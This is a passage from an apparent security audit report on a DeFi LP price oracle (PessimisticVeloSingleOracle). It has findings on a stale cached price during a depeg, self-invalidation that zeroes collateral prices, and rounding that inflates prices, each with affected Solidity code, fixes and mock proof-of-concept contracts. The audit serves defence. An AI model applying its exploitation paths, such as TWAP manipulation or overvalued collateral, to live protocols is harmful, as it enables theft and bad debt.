    if (useThreeDayLow && day > 1 && dailyUpdates[day - 2] > 0) {
      adjustedPrice = _minNonZeroPrice(adjustedPrice, dailyLow[day - 2]);
    }

    if (adjustedPrice == 0) {
      revert NoValidPriceUpdates();
    }
  }

... [lines 506-525 truncated]

  function _getFairReservesPricing(address _pool) internal view returns (uint256 fairReservesPricing) {
    // get what we need to calculate our reserves and pricing
    IVeloPool poolContract = IVeloPool(_pool);
    (uint256 reserve0, uint256 reserve1,) = poolContract.getReserves();

    // make sure our reserves are normalized to 18 decimals (looking at you, USDC)
    reserve0 = _normalizeReserve(reserve0, decimals0);
    reserve1 = _normalizeReserve(reserve1, decimals1);

    // pull our prices
    (uint256 price0, uint256 price1) = getTokenPrices();

    if (stable) {
      _validateStablePriceDeviation(price0, price1);
      fairReservesPricing =
        _calculate_stable_lp_token_price(poolContract.totalSupply(), price0, price1, reserve0, reserve1, 8);
    } else {
      uint256 k = _getVolatileGeometricMean(reserve0, reserve1); // xy = k, p0r0' = p1r1', this is in 1e18
      uint256 p = FixedPointMathLib.sqrt(price0 * 1e16 * price1); // boost this to 1e16 to give us more precision

      // we want k and total supply to have same number of decimals so price has decimals of chainlink oracle
      uint256 totalSupply = poolContract.totalSupply();
      fairReservesPricing = FixedPointMathLib.mulDivDownFullPrecision(2 * p, k, totalSupply) / 1e8;
      fairReservesPricing =
        _capVolatileSingleFeedPrice(fairReservesPricing, totalSupply, reserve0, reserve1, price0, price1);
    }
  }

  function _capVolatileSingleFeedPrice(
    uint256 _lpPrice,
    uint256 _totalSupply,
    uint256 _reserve0,
    uint256 _reserve1,
    uint256 _price0,
    uint256 _price1
  ) internal view returns (uint256 cappedPrice) {
    cappedPrice = _lpPrice;

    if (token0Feed != address(0) && token1Feed == address(0)) {
      uint256 cap = 2 * FixedPointMathLib.mulDivDownFullPrecision(_reserve0, _price0, _totalSupply);
      cappedPrice = _lpPrice > cap ? cap : _lpPrice;
    } else if (token1Feed != address(0) && token0Feed == address(0)) {
      uint256 cap = 2 * FixedPointMathLib.mulDivDownFullPrecision(_reserve1, _price1, _totalSupply);
      cappedPrice = _lpPrice > cap ? cap : _lpPrice;
    }
  }

  function _validateStablePriceDeviation(uint256 _price0, uint256 _price1) internal view {
    (uint256 higherPrice, uint256 lowerPrice) = _price0 > _price1 ? (_price0, _price1) : (_price1, _price0);
    uint256 priceDeviation = FixedPointMathLib.mulDivDownFullPrecision(higherPrice, DECIMALS, lowerPrice);

    if (priceDeviation > maxStablePriceDeviation) {
      revert StablePriceDeviation();
    }
  }
```
</details>

  - `_updatePrice()`
  - `_getAdjustedPrice()`
  - `_getFairReservesPricing()`
  - `_validateStablePriceDeviation()`

### Recommendation
Ensure the pessimistic read path fails closed when a stable pool is currently outside the allowed peg band. One approach is to re-fetch token prices inside `_getAdjustedPrice()` for stable pools and invoke `_validateStablePriceDeviation()` before returning cached lows. An alternative is to introduce an explicit invalidation flag: set it whenever `updatePrice()` detects `StablePriceDeviation` and clear it only after the pool returns within the configured band and a fresh update succeeds. This preserves the intended fail-closed behavior for untrusted stable pools without introducing a stale-price window:

```solidity
function _getAdjustedPrice(address _pool) internal view returns (uint256 adjustedPrice) {
    uint256 sequencerStartedAt = _checkSequencerUpAndGracePeriodOver();
    if (lastPriceUpdateTime <= sequencerStartedAt) {
        revert NoPostSequencerRecoveryPriceUpdate();
    }
    if (block.timestamp - lastPriceUpdateTime > maxPessimisticPriceAge) {
        revert PessimisticPriceStale();
    }

    // For stable pools, re-check current deviation before serving cached lows
    if (stable) {
        (uint256 price0, uint256 price1) = getTokenPrices();
        _validateStablePriceDeviation(price0, price1);
    }

    uint256 day = currentDay();
    // ... rest of existing logic
}
```

This ensures the oracle remains consistent: if the deviation check would reject a fresh update, it also rejects reads of older cached values until conditions normalize.

### Proof-of-Concept
<details>
<summary>`test/poc/StableDepegCachedPricePoCConfig.t.sol`:</summary>

```solidity
// SPDX-License-Identifier: GPL-3.0
pragma solidity 0.8.20;

abstract contract StableDepegCachedPricePoCConfig {
  uint256 internal constant MAX_TWAP_OBSERVATION_INTERVAL = 1 hours;
  uint256 internal constant MAX_STABLE_PRICE_DEVIATION = 1.05e18;
  uint256 internal constant MAX_PESSIMISTIC_PRICE_AGE = 2 hours;
}
```
</details>

**Command:**

`forge test --match-path test/poc/PoC.t.sol -vvv`

**Impact:**

The PoC shows that after a stable-pool depeg pushes token prices beyond the configured `maxStablePriceDeviation`, the live oracle path `getCurrentPoolPrice(false)` and fresh keeper updates via `updatePrice()` both revert with `StablePriceDeviation`, but the permissionless pessimistic path `getCurrentPoolPrice(true)` still returns the previously cached pre-depeg LP price until `maxPessimisticPriceAge` expires. This demonstrates bounded fail-open overvaluation of the LP oracle during the depeg window.

<a id="m-15-volatile-single-feed-velo-pools-can-self-invalidate-and-zero-collateral-prices-under-normal-spottwap-drift"></a>

## <span style="color:#eab308; font-weight:700;">M-15</span> Volatile single-feed Velo pools can self-invalidate and zero collateral prices under normal spot/TWAP drift

Status: <span style="color:#047857; font-weight:600; white-space:nowrap;">Resolved</span>

This finding was identified in the upstream commit 5db06811 in review [b89c7c9e](/scans/b89c7c9e-ea6a-4ce3-87bc-b73980e7367f?finding=aea4c2df-737b-4c3c-9d5b-3ea8f242e20c)

Severity: <span style="color:#eab308; font-weight:600;">Medium</span> ≈ Impact: <span style="color:#eab308; font-weight:600;">Medium</span> × Likelihood: <span style="color:#eab308; font-weight:600;">Medium</span>

### Summary
A volatile single-feed Velo pool oracle applies a stable-asset 5% deviation threshold to reserve-ratio moves, causing the oracle to reject normal market volatility as invalid. This revert propagates through the vault relayer and delayed oracle path, ultimately writing zero safety and liquidation prices for the affected collateral type and halting borrowing and liquidations.

### Description
The `PessimisticVeloSingleOracle` constructor caps `maxStablePriceDeviation` at 1.05e18 (5%) in `src/contracts/oracles/PessimisticVeloSingleOracle.sol:163-169`. When `_capSingleFeedPrice()` is called during price computation, it invokes `_validateSingleFeedCurrentReserves()` for every single-feed pool, including volatile pools. This validation compares the current reserve ratio `currentKnownReserve / currentDerivedReserve` against the TWAP reserve ratio `twapKnownReserve / twapDerivedReserve` and reverts with `SingleFeedReserveRatioDeviation()` if the deviation exceeds the 5% bound.

For volatile pools, a spot reserve ratio deviating by more than 5% from a multi-hour TWAP is a normal market condition rather than a manipulation signal. When this occurs, `_capSingleFeedPrice()` reverts, which makes `_getFairReservesPricing()` fail. The `_getAdjustedPrice()` function recomputes live price after selecting cached daily lows and treats a live-price failure as fatal, so even valid cached lows cannot prevent the read path from failing.

When this oracle is used through the reviewed `AbstractVeloVaultRelayer`, the revert converts into `(0, false)` from `getResultWithValidity()`. A `DelayedOracle` consuming that relayer becomes invalid after two keeper update cycles. Subsequently, `OracleJob.workUpdateCollateralPrice()` calls `OracleRelayer.updateCollateralPrice()`, which writes zero safety and liquidation prices into the SAFE engine. The `LiquidationEngine.liquidateSAFE` function rejects attempts to liquidate when `liquidationPrice == 0`, freezing liquidations for the affected collateral type.

### Impact Explanation
Once the affected oracle is integrated through the Velo vault relayer and delayed oracle path, a reserve-ratio move exceeding 5% causes the LP oracle to fail closed. After two keeper updates, `OracleRelayer` writes zero safety and liquidation prices for the collateral type. This halts normal borrowing operations and blocks liquidations for that collateral, creating a collateral-type liveness failure. If the market moves adversely while liquidations are frozen, the protocol can accumulate bad debt.

### Likelihood Explanation
No privileged actor is required to trigger the failure; any trader or ordinary market volatility can cause a 10% spot-versus-TWAP reserve-ratio move in a volatile single-feed pool. The bug applies specifically to deployments that use a single-feed volatile `PessimisticVeloSingleOracle` for collateral pricing, which the code supports but whose live deployment was not independently confirmed.

### Affected Code
<details>
<summary>

[src/contracts/oracles/PessimisticVeloSingleOracle.sol:163-169](https://github.com/hai-on-op/core/blob/5db068110b4bb05c7f2bed57f463ebcb7ce8f419/src/contracts/oracles/PessimisticVeloSingleOracle.sol#L163-L169)

</summary>

```solidity
    if (_maxStablePriceDeviation < DECIMALS) {
      revert StablePriceDeviationTooLow();
    }
    if (_maxStablePriceDeviation > MAX_STABLE_PRICE_DEVIATION) {
      revert StablePriceDeviationTooHigh();
    }
    maxStablePriceDeviation = _maxStablePriceDeviation;
```
</details>

  - Constructor handling of `maxStablePriceDeviation`

<details>
<summary>

[src/contracts/oracles/PessimisticVeloSingleOracle.sol:525-531](https://github.com/hai-on-op/core/blob/5db068110b4bb05c7f2bed57f463ebcb7ce8f419/src/contracts/oracles/PessimisticVeloSingleOracle.sol#L525-L531)

</summary>

```solidity
    uint256 livePrice = _getFairReservesPricing(_pool);
    if (livePrice == 0) {
      revert InvalidLpPrice();
    }
    if (livePrice < adjustedPrice) {
      adjustedPrice = livePrice;
    }
```
</details>

  - `_getAdjustedPrice()` live-price recomputation

<details>
<summary>

[src/contracts/oracles/PessimisticVeloSingleOracle.sol:553-576](https://github.com/hai-on-op/core/blob/5db068110b4bb05c7f2bed57f463ebcb7ce8f419/src/contracts/oracles/PessimisticVeloSingleOracle.sol#L553-L576)

</summary>

```solidity
  function _getFairReservesPricing(address _pool) internal view returns (uint256 fairReservesPricing) {
    // get what we need to calculate our reserves and pricing
    IVeloPool poolContract = IVeloPool(_pool);
    (uint256 reserve0, uint256 reserve1,) = poolContract.getReserves();

    // make sure our reserves are normalized to 18 decimals (looking at you, USDC)
    reserve0 = _normalizeReserve(reserve0, decimals0);
    reserve1 = _normalizeReserve(reserve1, decimals1);

    // pull our prices
    (uint256 price0, uint256 price1) = getTokenPrices();

    uint256 totalSupply = poolContract.totalSupply();

    if (stable) {
      _validateStablePriceDeviation(price0, price1);
    }
    fairReservesPricing = _fairReservesValue(totalSupply, price0, price1, reserve0, reserve1);

    // for single-feed pools (volatile or stable), bound the LP price by the value of the trusted (fed) side.
    // no-op for dual-feed pools.
    fairReservesPricing =
      _capSingleFeedPrice(poolContract, fairReservesPricing, totalSupply, reserve0, reserve1, price0, price1);
  }
```
</details>

  - `_getFairReservesPricing()`

<details>
<summary>

[src/contracts/oracles/PessimisticVeloSingleOracle.sol:598-620](https://github.com/hai-on-op/core/blob/5db068110b4bb05c7f2bed57f463ebcb7ce8f419/src/contracts/oracles/PessimisticVeloSingleOracle.sol#L598-L620)

</summary>

```solidity
  function _capSingleFeedPrice(
    IVeloPool _poolContract,
    uint256 _lpPrice,
    uint256 _totalSupply,
    uint256 _reserve0,
    uint256 _reserve1,
    uint256 _price0,
    uint256 _price1
  ) internal view returns (uint256 cappedPrice) {
    cappedPrice = _lpPrice;
    if (!_isSingleFeed()) return cappedPrice;

    _validateSingleFeedCurrentReserves(_poolContract, _reserve0, _reserve1);

    // Bound the LP price by the current value of the trusted side actually present in the pool.
    if (token0Feed != address(0)) {
      uint256 cap = 2 * FixedPointMathLib.mulDivDownFullPrecision(_reserve0, _price0, _totalSupply);
      cappedPrice = _lpPrice > cap ? cap : _lpPrice;
    } else {
      uint256 cap = 2 * FixedPointMathLib.mulDivDownFullPrecision(_reserve1, _price1, _totalSupply);
      cappedPrice = _lpPrice > cap ? cap : _lpPrice;
    }
  }
```
</details>

  - `_capSingleFeedPrice()`

<details>
<summary>

[src/contracts/oracles/PessimisticVeloSingleOracle.sol:622-649](https://github.com/hai-on-op/core/blob/5db068110b4bb05c7f2bed57f463ebcb7ce8f419/src/contracts/oracles/PessimisticVeloSingleOracle.sol#L622-L649)

</summary>

```solidity
  function _validateSingleFeedCurrentReserves(
    IVeloPool _poolContract,
    uint256 _currentReserve0,
    uint256 _currentReserve1
  ) internal view {
    (uint256 twapReserve0, uint256 twapReserve1) = _getAverageNormalizedTwapReserves(_poolContract);

    (uint256 currentKnownReserve, uint256 currentDerivedReserve) =
      token0Feed != address(0) ? (_currentReserve0, _currentReserve1) : (_currentReserve1, _currentReserve0);
    (uint256 twapKnownReserve, uint256 twapDerivedReserve) =
      token0Feed != address(0) ? (twapReserve0, twapReserve1) : (twapReserve1, twapReserve0);

    if (currentKnownReserve == 0 || currentDerivedReserve == 0 || twapKnownReserve == 0 || twapDerivedReserve == 0) {
      revert InvalidDerivedPrice();
    }

    uint256 currentReserveRatio =
      FixedPointMathLib.mulDivDownFullPrecision(currentKnownReserve, DECIMALS, currentDerivedReserve);
    uint256 twapReserveRatio = FixedPointMathLib.mulDivDownFullPrecision(twapKnownReserve, DECIMALS, twapDerivedReserve);

    (uint256 higherRatio, uint256 lowerRatio) = currentReserveRatio > twapReserveRatio
      ? (currentReserveRatio, twapReserveRatio)
      : (twapReserveRatio, currentReserveRatio);
    uint256 ratioDeviation = FixedPointMathLib.mulDivDownFullPrecision(higherRatio, DECIMALS, lowerRatio);
    if (ratioDeviation > maxStablePriceDeviation) {
      revert SingleFeedReserveRatioDeviation();
    }
  }
```
</details>

  - `_validateSingleFeedCurrentReserves()`

### Recommendation
Do not apply the stable-pool 5% deviation band to volatile single-feed pools. Either skip `_validateSingleFeedCurrentReserves()` when the pool is volatile and single-feed, or introduce a separate, explicitly configurable and much wider threshold for volatile pools while preserving the trusted-side LP price cap. Consider allowing the pessimistic read path to return a conservative cached low without discarding it solely because the volatile-only live guard fails, unless that live-path invalidation is strictly necessary and separately justified.

A possible implementation would check the pool type before validation:

```solidity
function _capSingleFeedPrice(
  IVeloPool _poolContract,
  uint256 _lpPrice,
  uint256 _totalSupply,
  uint256 _reserve0,
  uint256 _reserve1,
  uint256 _price0,
  uint256 _price1
) internal view returns (uint256 cappedPrice) {
  cappedPrice = _lpPrice;
  if (!_isSingleFeed()) return cappedPrice;

  // Only apply reserve-ratio validation to stable pools
  if (stable) {
    _validateSingleFeedCurrentReserves(_poolContract, _reserve0, _reserve1);
  }

  // Bound the LP price by the current value of the trusted side
  if (token0Feed != address(0)) {
    uint256 cap = 2 * FixedPointMathLib.mulDivDownFullPrecision(_reserve0, _price0, _totalSupply);
    cappedPrice = _lpPrice > cap ? cap : _lpPrice;
  } else {
    uint256 cap = 2 * FixedPointMathLib.mulDivDownFullPrecision(_reserve1, _price1, _totalSupply);
    cappedPrice = _lpPrice > cap ? cap : _lpPrice;
  }
}
```

Alternatively, introduce a separate `maxVolatilePriceDeviation` parameter (defaulting to a much wider band such as 20-30%) and use it in place of `maxStablePriceDeviation` when `stable == false`. Whichever approach is chosen, ensure the pessimistic read path does not fail solely because the volatile-only guard rejects a live price that already has a valid cached low available.

### Proof-of-Concept
<details>
<summary>`test/poc/PoCVaultRelayer.sol`:</summary>

```solidity
// SPDX-License-Identifier: GPL-3.0
pragma solidity 0.8.20;

import {AbstractVeloVaultRelayer} from '@contracts/oracles/AbstractVeloVaultRelayer.sol';
import {IVeloPool} from '@interfaces/external/IVeloPool.sol';
import {IPessimisticVeloLpOracle} from '@interfaces/external/IPessimisticVeloLpOracle.sol';

contract PoCVeloVaultRelayer is AbstractVeloVaultRelayer {
  uint256 internal _pricePerFullShare;

  constructor(
    IVeloPool _veloPool,
    IPessimisticVeloLpOracle _veloLpOracle,
    uint256 __pricePerFullShare
  ) AbstractVeloVaultRelayer(_veloPool, _veloLpOracle, 'PoCVeloVaultRelayer / USD') {
    _pricePerFullShare = __pricePerFullShare;
    _initializePricePerFullShare();
  }

  function setPricePerFullShare(uint256 __pricePerFullShare) external {
    _pricePerFullShare = __pricePerFullShare;
  }

  function _getPricePerFullShare() internal view override returns (uint256 __pricePerFullShare) {
    return _pricePerFullShare;
  }
}

contract PoCSafeEngine {
  bytes32 public lastCType;
  uint256 public lastSafetyPrice;
  uint256 public lastLiquidationPrice;

  function updateCollateralPrice(bytes32 _cType, uint256 _safetyPrice, uint256 _liquidationPrice) external {
    lastCType = _cType;
    lastSafetyPrice = _safetyPrice;
    lastLiquidationPrice = _liquidationPrice;
  }
}

contract PoCMockTreasury {
  address public lastReceiver;
  uint256 public lastAmount;

  function pullFunds(address _dstAccount, uint256 _wad) external {
    lastReceiver = _dstAccount;
    lastAmount = _wad;
  }
}

contract PoCMockPIDRateSetter {
  bool public called;

  function updateRate() external {
    called = true;
  }
}
```
</details>

**Command:**

`forge test --match-path test/poc/PoC.t.sol -vvv`

**Impact:**

The PoC demonstrates that a volatile single-feed `PessimisticVeloSingleOracle` becomes unreadable when spot reserves diverge by more than 5% from the TWAP window, causing `getCurrentPoolPrice(false)` to revert with `SingleFeedReserveRatioDeviation`.

It also demonstrates the downstream fail-closed path using real reviewed entrypoints: the oracle revert makes `AbstractVeloVaultRelayer.getResultWithValidity()` return `(0,false)`, a real `DelayedOracle` propagates that invalidity over two keeper cycles, and a real `OracleJob.workUpdateCollateralPrice()` call causes a real `OracleRelayer.updateCollateralPrice()` call to write zero safety and liquidation prices into the SAFE-engine-facing sink.

The executed test run passed with 3/3 tests successful.

<a id="l-01-fixed-tiny-twap-quote-overvalues-low-precision-missing-feed-tokens"></a>

## <span style="color:#3b82f6; font-weight:700;">L-01</span> Fixed tiny TWAP quote overvalues low-precision missing-feed tokens

Status: <span style="color:#047857; font-weight:600; white-space:nowrap;">Resolved</span>

Severity: <span style="color:#3b82f6; font-weight:600;">Low</span> ≈ Impact: <span style="color:#eab308; font-weight:600;">Medium</span> × Likelihood: <span style="color:#3b82f6; font-weight:600;">Low</span>

### Summary
When only one token in a Velodrome pool has a Chainlink price feed, the oracle derives the other token's USD price by requesting a TWAP quote for a fixed 0.01 units of the fed token. For expensive or coarse-decimal non-Chainlink tokens, this tiny quote returns only a few raw units, which are then rounded down by integer division. Because the rounded-down output is used as a denominator in the price calculation, the inferred missing-token price becomes inflated, potentially overvaluing LP collateral used in lending markets or vault integrations.

### Description
The `getTokenPrices()` function in `PessimisticVeloSingleOracle.sol:348-364` handles pools where only one token has a Chainlink feed. When `token0` has a feed but `token1` does not, the oracle computes `price1 = (price0 * decimals1) / (getTwapPrice(token0, decimals0 / 100) * 100)`. Similarly, when only `token1` has a feed, it computes `price0 = (price1 * decimals0) / (getTwapPrice(token1, decimals1 / 100) * 100)`.

The `getTwapPrice()` function calls `_getMarginalAmountOut()` to compute how many output tokens would be received for the input amount across multiple TWAP samples. The `_getMarginalAmountOut()` function performs raw-unit calculations using floor division. For volatile pools, it returns `FixedPointMathLib.mulDivDown(_amountIn, reserveB, reserveA)`. For stable pools, it normalizes reserves to 18 decimals, applies the stable curve derivative, and rescales back to raw output units, again using floor division throughout.

When the Chainlink-priced token amount is fixed at `decimalsX / 100` (i.e., 0.01 tokens), the resulting TWAP output for an expensive or low-decimal missing-feed token can be only a few raw units. For example, a pool with USDC (6 decimals) and an 8-decimal token worth $600,000 would return approximately 1.67 raw units of the missing token for a 0.01 USDC input. Integer floor division rounds this to 1 raw unit. The smaller denominator then inflates the calculated missing-token price: `price1 = (1e8 * 1e8) / (1 * 100) = 1e14`, representing $1,000,000 instead of the true $600,000.

The inflated token price feeds directly into `_getFairReservesPricing()`, which calculates the LP token value. For a balanced volatile pool, the fair reserves price scales with the square root of the product of the two token prices. An inflated missing-token price therefore produces an inflated LP price. The `updatePrice()` function records this inflated value as the daily low when called by an operator, and both `getCurrentPoolPrice()` and vault pricing functions return the overvalued result to downstream consumers such as lending protocols or collateral managers.

If the TWAP quote rounds down to zero, the division by zero or subsequent arithmetic would cause the price calculation to revert, resulting in unavailability of pricing for the affected collateral.

### Impact Explanation
For a Velodrome LP collateral market where the missing-feed token has insufficient raw precision relative to its value, the oracle deterministically reports an inflated collateral price. A concrete example shows that if a 0.01 USDC quote should yield 1.67 raw units of an 8-decimal $600,000 token, floor rounding to 1 unit overstates the missing token by approximately 66%, leading to roughly 29% LP overvaluation in a balanced volatile pool. Lending protocols or vault systems that rely on this oracle for collateral valuation will grant borrowers excess borrowing power, enabling extraction of bad debt. If the quote rounds to zero, the affected pricing path reverts entirely, causing feature-level unavailability for that collateral.

### Likelihood Explanation
The public pricing functions are reachable through `getCurrentPoolPrice()` and vault price queries, and the permissioned `updatePrice()` path records the same inflated value when invoked by an operator. However, the pool address, feed configuration, token decimals, and collateral listing are all deployment or governance decisions. Exploitation requires an already-listed one-feed pool where the non-Chainlink token is expensive or coarse-decimal enough that 0.01 of the fed token converts to only a few raw units; ordinary 18-decimal or similarly priced tokens have negligible rounding error, and dual-feed pools are unaffected.

### Affected Code
<details>
<summary>

[src/contracts/oracles/PessimisticVeloSingleOracle.sol:323-346](https://github.com/hai-on-op/core/blob/58720af2a39838ab983435be8b05eecb1b59d4d7/src/contracts/oracles/PessimisticVeloSingleOracle.sol#L323-L346)

</summary>

```solidity
  function getTwapPrice(address _token, uint256 _tokenAmount) public view returns (uint256 twapPrice) {
    IVeloPool poolContract = IVeloPool(pool);

    uint256 length = poolContract.observationLength() - 1;
    uint256 i = length - points;

    for (; i < length;) {
      IVeloPool.Observation memory nextObservation = poolContract.observations(i + 1);
      IVeloPool.Observation memory currentObservation = poolContract.observations(i);
      uint256 timeElapsed = nextObservation.timestamp - currentObservation.timestamp;
      uint256 reserve0Average =
        (nextObservation.reserve0Cumulative - currentObservation.reserve0Cumulative) / timeElapsed;
      uint256 reserve1Average =
        (nextObservation.reserve1Cumulative - currentObservation.reserve1Cumulative) / timeElapsed;

      twapPrice += _getMarginalAmountOut(_token, _tokenAmount, reserve0Average, reserve1Average);

      unchecked {
        i++;
      }
    }

    twapPrice /= points;
  }
```
</details>

  - `getTwapPrice()`

<details>
<summary>

[src/contracts/oracles/PessimisticVeloSingleOracle.sol:348-364](https://github.com/hai-on-op/core/blob/58720af2a39838ab983435be8b05eecb1b59d4d7/src/contracts/oracles/PessimisticVeloSingleOracle.sol#L348-L364)

</summary>

```solidity
  // by default we use 0.01 tokens in this function to more accurately price small pools
  function getTokenPrices() public view returns (uint256 price0, uint256 price1) {
    // check if we have chainlink feeds or TWAP for each token
    if (token0Feed != address(0)) {
      price0 = getChainlinkPrice(0); // returned with 8 decimals
      if (token1Feed != address(0)) {
        price1 = getChainlinkPrice(1); // returned with 8 decimals
      } else {
        // get twap price for token1. this is the amount of token1 we would get from 0.01 token0
        price1 = (price0 * decimals1) / (getTwapPrice(token0, decimals0 / 100) * 100);
      }
    } else if (token1Feed != address(0)) {
      price1 = getChainlinkPrice(1); // returned with 8 decimals
      // get twap price for token0. this is the amount of token0 we would get from 0.01 token1
      price0 = (price1 * decimals0) / (getTwapPrice(token1, decimals1 / 100) * 100);
    }
  }
```
</details>

  - `getTokenPrices()`

<details>
<summary>

[src/contracts/oracles/PessimisticVeloSingleOracle.sol:431-452](https://github.com/hai-on-op/core/blob/58720af2a39838ab983435be8b05eecb1b59d4d7/src/contracts/oracles/PessimisticVeloSingleOracle.sol#L431-L452)

</summary>

```solidity
  function _getFairReservesPricing(address _pool) internal view returns (uint256 fairReservesPricing) {
    // get what we need to calculate our reserves and pricing
    IVeloPool poolContract = IVeloPool(_pool);
    (uint256 reserve0, uint256 reserve1,) = poolContract.getReserves();

    // make sure our reserves are normalized to 18 decimals (looking at you, USDC)
    reserve0 = (reserve0 * DECIMALS) / decimals0;
    reserve1 = (reserve1 * DECIMALS) / decimals1;

    // pull our prices
    (uint256 price0, uint256 price1) = getTokenPrices();

    if (stable) {
      fairReservesPricing =
        _calculate_stable_lp_token_price(poolContract.totalSupply(), price0, price1, reserve0, reserve1, 8);
    } else {
      uint256 k = FixedPointMathLib.sqrt(reserve0 * reserve1); // xy = k, p0r0' = p1r1', this is in 1e18
      uint256 p = FixedPointMathLib.sqrt(price0 * 1e16 * price1); // boost this to 1e16 to give us more precision

      // we want k and total supply to have same number of decimals so price has decimals of chainlink oracle
      fairReservesPricing = (2 * p * k) / (1e8 * poolContract.totalSupply());
    }
```
</details>

  - `_getFairReservesPricing()`

<details>
<summary>

[src/contracts/oracles/PessimisticVeloSingleOracle.sol:455-478](https://github.com/hai-on-op/core/blob/58720af2a39838ab983435be8b05eecb1b59d4d7/src/contracts/oracles/PessimisticVeloSingleOracle.sol#L455-L478)

</summary>

```solidity
  function _getMarginalAmountOut(
    address _token,
    uint256 _amountIn,
    uint256 _reserve0,
    uint256 _reserve1
  ) internal view returns (uint256 amountOut) {
    bool tokenInIsToken0 = _token == token0;

    if (stable) {
      uint256 normalizedReserve0 = (_reserve0 * DECIMALS) / decimals0;
      uint256 normalizedReserve1 = (_reserve1 * DECIMALS) / decimals1;
      (uint256 reserveA, uint256 reserveB) =
        tokenInIsToken0 ? (normalizedReserve0, normalizedReserve1) : (normalizedReserve1, normalizedReserve0);
      uint256 normalizedAmountIn = (_amountIn * DECIMALS) / (tokenInIsToken0 ? decimals0 : decimals1);
      uint256 normalizedAmountOut = FixedPointMathLib.mulDivDown(
        normalizedAmountIn, _stableDerivative(reserveB, reserveA), _stableDerivative(reserveA, reserveB)
      );

      amountOut = (normalizedAmountOut * (tokenInIsToken0 ? decimals1 : decimals0)) / DECIMALS;
    } else {
      (uint256 reserveA, uint256 reserveB) = tokenInIsToken0 ? (_reserve0, _reserve1) : (_reserve1, _reserve0);
      amountOut = FixedPointMathLib.mulDivDown(_amountIn, reserveB, reserveA);
    }
  }
```
</details>

  - `_getMarginalAmountOut()`

### Recommendation
Replace the fixed 0.01-token quote with a high-precision computation of the missing-token price derived from reserve or stable-curve derivative ratios. For volatile pools, calculate the missing-token price as `priceMissing = priceKnown * reserve0Average * decimalsMissing / reserve1Average / decimalsKnown` using `mulDiv` operations that preserve sufficient precision and round conservatively (downward when pricing collateral). For stable pools, compute the derivative ratio in a high-precision fixed-point domain and rescale only at the final step, ensuring that the final division rounds down rather than up.

Alternatively, dynamically select a quote amount large enough to guarantee that the TWAP output exceeds a strict minimum raw-unit threshold (for example, at least 1000 raw units). Revert or require dual Chainlink feeds if the precision threshold cannot be met. This approach ensures that raw-unit floor rounding introduces only a negligible relative error before the value is used as a price denominator.

Either solution should include a comment explaining the precision requirement and the conservative rounding direction when the missing-token price is used for collateral valuation.

<a id="l-02-twap-derived-stable-pool-prices-can-prevent-pessimistic-lp-updates"></a>

## <span style="color:#3b82f6; font-weight:700;">L-02</span> TWAP-derived stable-pool prices can prevent pessimistic LP updates

Status: <span style="color:#6d28d9; font-weight:600; white-space:nowrap;">Acknowledged</span>

Severity: <span style="color:#3b82f6; font-weight:600;">Low</span> ≈ Impact: <span style="color:#eab308; font-weight:600;">Medium</span> × Likelihood: <span style="color:#3b82f6; font-weight:600;">Low</span>

### Summary
When the oracle computes stable LP pricing for pools where only one token has a Chainlink feed, extremely imbalanced TWAP observations can produce a zero or near-zero denominator that causes arithmetic reverts during derived-price calculation or subsequent fair-reserve cubing operations. These reverts occur before the daily update counter is incremented, preventing any successful price recording for that day. If the condition persists across both today and yesterday, pessimistic pricing becomes unavailable to downstream consumers.

### Description
The oracle's `updatePrice()` flow calls `_updatePrice()`, which computes the current LP price via `_getFairReservesPricing()` before incrementing `dailyUpdates[day]`. For stable pools with only one Chainlink feed, `getTokenPrices()` derives the missing token price by dividing the known price by the Velodrome TWAP quote scaled by 100. This TWAP quote, computed in `getTwapPrice()` from averaged pool reserves, has no enforced lower bound and can round to zero or become very small when the pool is highly imbalanced over the observation window.

A zero TWAP quote triggers immediate division-by-zero reverts in `getTokenPrices()`. A nonzero but very small quote produces an extremely large derived token price that is then scaled to 18 decimals and fed into `_calculate_stable_lp_token_price()` at `PessimisticVeloSingleOracle.sol:482-505`. This function performs high-order fixed-point arithmetic: cubing each token price with `rpow()` at `FixedPointMathLib.sol:100-175`, multiplying the cubed prices via `mulWadDown()`, and scaling intermediate results with `fair * 1e18` before taking nested square roots. Any of these operations can overflow or exceed assembly-enforced bounds when the derived price is extreme, causing the entire update transaction to revert atomically.

Because the revert precedes the increment of `dailyUpdates[currentDay()]`, no successful daily update is recorded. The `_getAdjustedPrice()` function at `PessimisticVeloSingleOracle.sol:401-428` checks for at least one update today or yesterday; if both counters remain zero, it reverts with `NoRecentPriceUpdates()`. This blocks any pessimistic read via `getCurrentPoolPrice(true)`, leaving downstream integrations unable to retrieve a collateral price for the affected pool.

### Impact Explanation
Downstream systems that rely on pessimistic LP pricing lose oracle availability for the affected collateral. When operators cannot record any successful update for today or yesterday, calls to `getCurrentPoolPrice(true)` and any pessimistic vault pricing functions revert. Collateral relayers or liquidation bots using this mode cannot refresh safety or liquidation prices, which may delay liquidations, block borrowing operations, or stall price-dependent actions for users with positions backed by that LP token. The issue does not directly extract funds but removes a functional component from the collateral pricing pipeline.

### Likelihood Explanation
Exploitation requires a stable pool deployment where only one token has a Chainlink feed, consumers that actually use pessimistic pricing, and sustained TWAP imbalance whenever operators attempt updates across two consecutive days. This is explicitly supported but non-default; manipulating AMM observations over the configured window demands capital and timing control that is expensive for deep pools but feasible for thin or weakly arbitraged markets.

### Affected Code
<details>
<summary>

[src/contracts/oracles/PessimisticVeloSingleOracle.sol:371-394](https://github.com/hai-on-op/core/blob/58720af2a39838ab983435be8b05eecb1b59d4d7/src/contracts/oracles/PessimisticVeloSingleOracle.sol#L371-L394)

</summary>

```solidity
  function updatePrice() external {
    // don't let just anyone update deez prices
    if (!operator[msg.sender]) {
      revert NotOperator();
    }
    _updatePrice();
  }

  // internal logic to update our stored daily low pool prices
  function _updatePrice() internal {
    // get current fair reserves pricing
    uint256 currentPrice = _getFairReservesPricing(pool);

    // increment our counter whether we store the price or not
    uint256 day = currentDay();
    dailyUpdates[day] += 1;

    // store price if it's today's low
    uint256 todaysLow = dailyLow[day];
    if (todaysLow == 0 || currentPrice < todaysLow) {
      dailyLow[day] = currentPrice;
      emit RecordDailyLow(currentPrice);
    }
  }
```
</details>

  - `updatePrice()`
  - `_updatePrice()`

<details>
<summary>

[src/contracts/oracles/PessimisticVeloSingleOracle.sol:401-428](https://github.com/hai-on-op/core/blob/58720af2a39838ab983435be8b05eecb1b59d4d7/src/contracts/oracles/PessimisticVeloSingleOracle.sol#L401-L428)

</summary>

```solidity
  function _getAdjustedPrice(address _pool) internal view returns (uint256 adjustedPrice) {
    // start off with our standard price
    uint256 day = currentDay();

